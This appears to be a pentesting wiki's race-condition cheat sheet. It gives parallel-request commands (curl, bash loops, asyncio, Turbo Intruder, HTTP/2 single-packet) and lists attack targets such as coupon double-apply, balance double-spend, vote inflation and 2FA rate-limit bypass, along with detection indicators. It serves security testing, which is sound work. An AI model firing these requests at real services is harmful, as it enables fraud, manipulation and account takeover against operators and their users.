---
title: "Race Condition Cheat Sheet: Parallel Requests and HTTP/2"
description: >-
  Race condition testing with parallel requests, Turbo Intruder and HTTP/2 techniques to check duplicate actions, limits and shared state.
icon: stopwatch
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Race Condition

## Race Condition — Cheat Sheet

{% hint style="info" %}
**What is Race Condition?**

A race condition occurs when overlapping operations violate a rule that would hold if each operation completed alone. The key evidence is an invalid final state, such as duplicate redemption or excess allocation, rather than simultaneous successful status codes.
{% endhint %}

<details open>

<summary>Parallel Request Techniques</summary>

{% code title="Curl parallel mode — same request 50x simultaneously" overflow="wrap" %}
```bash
curl --parallel --parallel-max 50 -X POST https://target/api/redeem -d "code=GIFT123" -H "Cookie: session=abc" url url url
```
{% endcode %}

{% code title="Bash fork bomb — 100 concurrent requests" overflow="wrap" %}
```bash
for i in $(seq 1 100); do curl -s -X POST https://target/api/transfer -d "amount=1&to=attacker" -H "Cookie: sess=abc" & done; wait
```
{% endcode %}

{% code title="Python asyncio — 100 concurrent POST requests" overflow="wrap" %}
```python
import asyncio, aiohttp
async def race():
  async with aiohttp.ClientSession() as s:
    tasks = [s.post(url, data=payload, cookies=cookies) for _ in range(100)]
    return await asyncio.gather(*tasks)
```
{% endcode %}

{% code title="JavaScript Promise.all — 50 parallel fetches from browser console" overflow="wrap" %}
```text
Promise.all(Array(50).fill().map(() => fetch("/api/withdraw", {method:"POST",body:JSON.stringify({amount:100}),headers:{"Content-Type":"application/json"}})))
```
{% endcode %}

</details>

<details open>

<summary>Turbo Intruder (Burp Extension)</summary>

{% code title="Turbo Intruder — gate-based race (all requests released simultaneously)" overflow="wrap" %}
```python
def queueRequests(target, wordlists):
  engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=50, requestsPerConnection=1, pipeline=False)
  for i in range(50):
    engine.queue(target.req, gate="race")
  engine.openGate("race")
```
{% endcode %}

{% code title="Turbo Intruder — HTTP pipelining (single connection, 50 pipelined requests)" overflow="wrap" %}
```python
def queueRequests(target, wordlists):
  engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=1, requestsPerConnection=50, pipeline=True)
  for i in range(50):
    engine.queue(target.req)
```
{% endcode %}

{% code title="Turbo Intruder — 30 connections, single gate release" overflow="wrap" %}
```text
engine = RequestEngine(endpoint=target.endpoint, concurrentConnections=30, requestsPerConnection=1, pipeline=False)
for i in range(30):
  engine.queue(target.req, gate="go")
engine.openGate("go")
```
{% endcode %}

</details>

<details open>

<summary>Common Race Targets</summary>

{% code title="Coupon / promo code double-apply" overflow="wrap" %}
```text
POST /api/coupon/apply
{"code": "DISCOUNT50"}

# Send 20x in parallel — coupon applied multiple times
```
{% endcode %}

{% code title="Balance transfer — double-spend / overdraft" overflow="wrap" %}
```text
POST /api/transfer
{"from": "attacker", "to": "victim", "amount": 100}

# Send 50x — balance may go negative
```
{% endcode %}

{% code title="Vote manipulation — bypass one-vote-per-user" overflow="wrap" %}
```text
POST /api/vote
{"option": "A"}

# Send 100x — vote counted multiple times
```
{% endcode %}

{% code title="Follow/like inflation" overflow="wrap" %}
```text
POST /api/follow
{"user_id": 123}

# Send 30x — follower count inflated
```
{% endcode %}

{% code title="Invite acceptance race — duplicate membership" overflow="wrap" %}
```text
POST /api/invite/accept
{"invite_id": "abc"}

# Send 10x — invite consumed but user added multiple times
```
{% endcode %}

{% code title="2FA brute-force via race condition" overflow="wrap" %}
```text
POST /api/2fa/verify
{"code": "123456"}

# Send 20x with different codes — bypass rate limit on 2FA
```
{% endcode %}

</details>

<details open>

<summary>HTTP/2 Single-Packet Attack</summary>

{% code title="HTTP/2 single-packet technique — eliminates network jitter for precise race window" overflow="wrap" %}
```text
# HTTP/2 multiplexing — all requests in a single TCP packet
# Use Burp's "Send group in parallel" or h2spacer
# Steps:
# 1. Capture request in Burp Repeater
# 2. Duplicate to 20 tabs
# 3. Select all → "Send group in parallel (single-packet attack)"
```
{% endcode %}

{% code title="h2spacer — purpose-built HTTP/2 race condition tool" overflow="wrap" %}
```bash
# h2spacer tool:
python3 h2spacer.py -u https://target/api/redeem -m POST -d "code=GIFT" -H "Cookie: s=abc" -t 50
```
{% endcode %}

</details>

<details open>

<summary>Detection &amp; Indicators</summary>

{% code title="Indicators of race-vulnerable endpoints" overflow="wrap" %}
```text
# Signs a race condition exists:
# 1. Action is idempotent but has side effects (debit, credit, counter)
# 2. Check-then-act pattern without locking
# 3. "Already used" error on retry (but first batch succeeds)
# 4. Database uses READ COMMITTED (not SERIALIZABLE)
# 5. Response time varies under parallel load
```
{% endcode %}

{% code title="Validation — check how many parallel requests succeed" overflow="wrap" %}
```text
# Verify: compare response bodies
# If 20/50 requests return success instead of 1/50,
# the endpoint is race-vulnerable
```
{% endcode %}

</details>
